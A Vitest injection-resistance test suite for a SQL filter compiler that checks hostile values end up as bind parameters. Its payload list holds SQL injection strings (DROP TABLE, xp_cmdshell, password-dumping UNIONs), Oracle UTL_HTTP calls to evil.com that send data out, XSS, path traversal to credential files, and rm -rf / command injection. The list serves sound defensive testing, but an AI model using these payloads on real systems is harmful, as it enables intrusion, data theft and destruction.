import { describe, it, expect } from "vitest";
import { compileFilters, type FilterFieldMeta } from "../../apps/api/src/domain/compiler/filters.js";
import { BindMap } from "../../apps/api/src/domain/compiler/binds.js";
import type { FilterNode } from "../../apps/api/src/domain/compiler/filterTree.js";

/**
 * Injection Test Suite
 *
 * Tests that malicious filter values are safely handled via bind parameters.
 * The core security guarantee: user values NEVER appear in SQL text — only in binds.
 */

const fields: FilterFieldMeta[] = [
  { fieldKey: "NAME", expression: '"NAME"', dataxDataType: "TEXT", isCaseInsensitive: false },
  { fieldKey: "ID", expression: '"ID"', dataxDataType: "NUMBER", isCaseInsensitive: false },
  { fieldKey: "STATUS", expression: '"STATUS"', dataxDataType: "TEXT", isCaseInsensitive: true },
];

// 60 hostile payloads
const HOSTILE_PAYLOADS = [
  // SQL injection
  "'; DROP TABLE users; --",
  "' OR '1'='1",
  "' OR 1=1 --",
  "' OR 1=1 #",
  "' OR 1=1 /*",
  "admin'--",
  "admin' #",
  "admin'/*",
  "' OR ''='",
  "') OR ('1'='1",
  "1' OR '1'='1' /*",
  "1; DROP TABLE users",
  "1; EXEC xp_cmdshell('format c:')",
  "1; EXECUTE IMMEDIATE 'DROP TABLE users'",
  "' UNION SELECT * FROM users --",
  "' UNION ALL SELECT null,null,null FROM dual --",
  "1 UNION SELECT password FROM users --",
  "'; EXEC sp_addlogin 'hacker','pass' --",
  "1; ALTER USER scott IDENTIFIED BY tiger --",
  "' AND 1=CONVERT(int,(SELECT TOP 1 username FROM users)) --",

  // Oracle-specific injection
  "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5) --",
  "' OR UTL_HTTP.REQUEST('http://evil.com')='1' --",
  "'; EXEC UTL_HTTP.REQUEST('http://evil.com/'||USER) --",
  "' AND (SELECT COUNT(*) FROM all_tables)>0 --",
  "' UNION SELECT table_name FROM all_tables --",
  "' UNION SELECT column_name FROM all_tab_columns --",
  "' AND SYS.DBMS_SQL.EXECUTE('DROP TABLE users')>0 --",
  "' OR EXISTS(SELECT 1 FROM all_users) --",
  "'; CREATE TABLE evil AS SELECT * FROM users --",
  "1 UNION SELECT password FROM dba_users --",

  // XSS in value
  '<script>alert("xss")</script>',
  '<img src=x onerror=alert(1)>',
  '"><script>alert(1)</script>',
  "javascript:alert(1)",
  '<svg onload=alert(1)>',
  '<iframe src="javascript:alert(1)">',
  '<body onload=alert(1)>',
  '"><img src=x onerror=alert(1)>',
  "';alert(1)//",
  "<script>document.cookie</script>",

  // Unicode / encoding tricks
  "test\u0000null",
  "test\u0008backspace",
  "%27%20OR%201%3D1",
  "test%00injection",
  "\u200B\u200C\u200D",
  "\u0027 OR 1=1",

  // Path traversal
  "../../../etc/passwd",
  "..\\..\\..\\windows\\system32\\config\\sam",
  "%2e%2e%2f%2e%2e%2f",

  // Command injection
  "`rm -rf /`",
  "$(rm -rf /)",
  "|rm -rf /",
  "; rm -rf /",
  "&& rm -rf /",

  // LDAP injection
  "*)(&",
  "*()|&'",
  "admin)(&)",
];

describe("Injection Resistance", () => {
  describe("All hostile payloads must end up as bind values, not in SQL text", () => {
    for (let i = 0; i < HOSTILE_PAYLOADS.length; i++) {
      const payload = HOSTILE_PAYLOADS[i]!;

      it(`payload ${i + 1}: rejects or safely binds: ${payload.substring(0, 50)}...`, () => {
        const tree: FilterNode = {
          type: "condition",
          fieldKey: "NAME",
          operator: "EQ",
          value: payload,
        };
        const binds = new BindMap();
        const sql = compileFilters(tree, fields, binds);

        // SQL should not contain the raw payload
        expect(sql).not.toContain(payload);

        // The value should be in binds, not in the SQL string
        if (sql) {
          const params = binds.toParams();
          const bindValues = Object.values(params);
          // Either the value is in binds (safe) or the filter was rejected (also safe)
          if (bindValues.length > 0) {
            expect(bindValues).toContain(payload);
          }
        }
      });
    }
  });

  describe("SQL text never contains user values", () => {
    it("LIKE filter value is in binds", () => {
      const tree: FilterNode = {
        type: "condition",
        fieldKey: "NAME",
        operator: "LIKE",
        value: "test'; DROP TABLE users; --",
      };
      const binds = new BindMap();
      const sql = compileFilters(tree, fields, binds);
      expect(sql).not.toContain("DROP TABLE");
      expect(sql).toContain(":NAME_");
      const params = binds.toParams();
      expect(params.NAME_0).toBe("%test'; DROP TABLE users; --%");
    });

    it("IN filter values are in binds", () => {
      const tree: FilterNode = {
        type: "condition",
        fieldKey: "NAME",
        operator: "IN",
        value: ["admin'--", "test"],
      };
      const binds = new BindMap();
      const sql = compileFilters(tree, fields, binds);
      expect(sql).not.toContain("admin'--");
      const params = binds.toParams();
      const key = Object.keys(params).find((k) => k.startsWith("NAME_"))!;
      expect(params[key]).toContain("admin'--");
    });

    it("BETWEEN values are in binds", () => {
      const tree: FilterNode = {
        type: "condition",
        fieldKey: "ID",
        operator: "BETWEEN",
        value: 1,
        value2: 100,
      };
      const binds = new BindMap();
      const sql = compileFilters(tree, fields, binds);
      expect(sql).not.toBeNull();
      expect(sql).not.toContain("100; DROP TABLE users");
      expect(sql).not.toContain("1=1");
      expect(binds.size).toBe(2);
    });
  });

  describe("STARTS_WITH and ENDS_WITH safely wrap wildcards", () => {
    it("STARTS_WITH adds trailing wildcard", () => {
      const tree: FilterNode = {
        type: "condition",
        fieldKey: "NAME",
        operator: "STARTS_WITH",
        value: "admin",
      };
      const binds = new BindMap();
      compileFilters(tree, fields, binds);
      expect(binds.toParams().NAME_0).toBe("admin%");
    });

    it("ENDS_WITH adds leading wildcard", () => {
      const tree: FilterNode = {
        type: "condition",
        fieldKey: "NAME",
        operator: "ENDS_WITH",
        value: "admin",
      };
      const binds = new BindMap();
      compileFilters(tree, fields, binds);
      expect(binds.toParams().NAME_0).toBe("%admin");
    });
  });

  describe("Coercion safety", () => {
    it("rejects non-numeric value for NUMBER field", () => {
      const tree: FilterNode = {
        type: "condition",
        fieldKey: "ID",
        operator: "EQ",
        value: "not_a_number",
      };
      const binds = new BindMap();
      const sql = compileFilters(tree, fields, binds);
      // Should return null because coercion fails
      expect(sql).toBeNull();
    });

    it("accepts numeric string for NUMBER field", () => {
      const tree: FilterNode = {
        type: "condition",
        fieldKey: "ID",
        operator: "EQ",
        value: "42",
      };
      const binds = new BindMap();
      const sql = compileFilters(tree, fields, binds);
      expect(sql).not.toBeNull();
      expect(binds.toParams().ID_0).toBe(42);
    });
  });
});
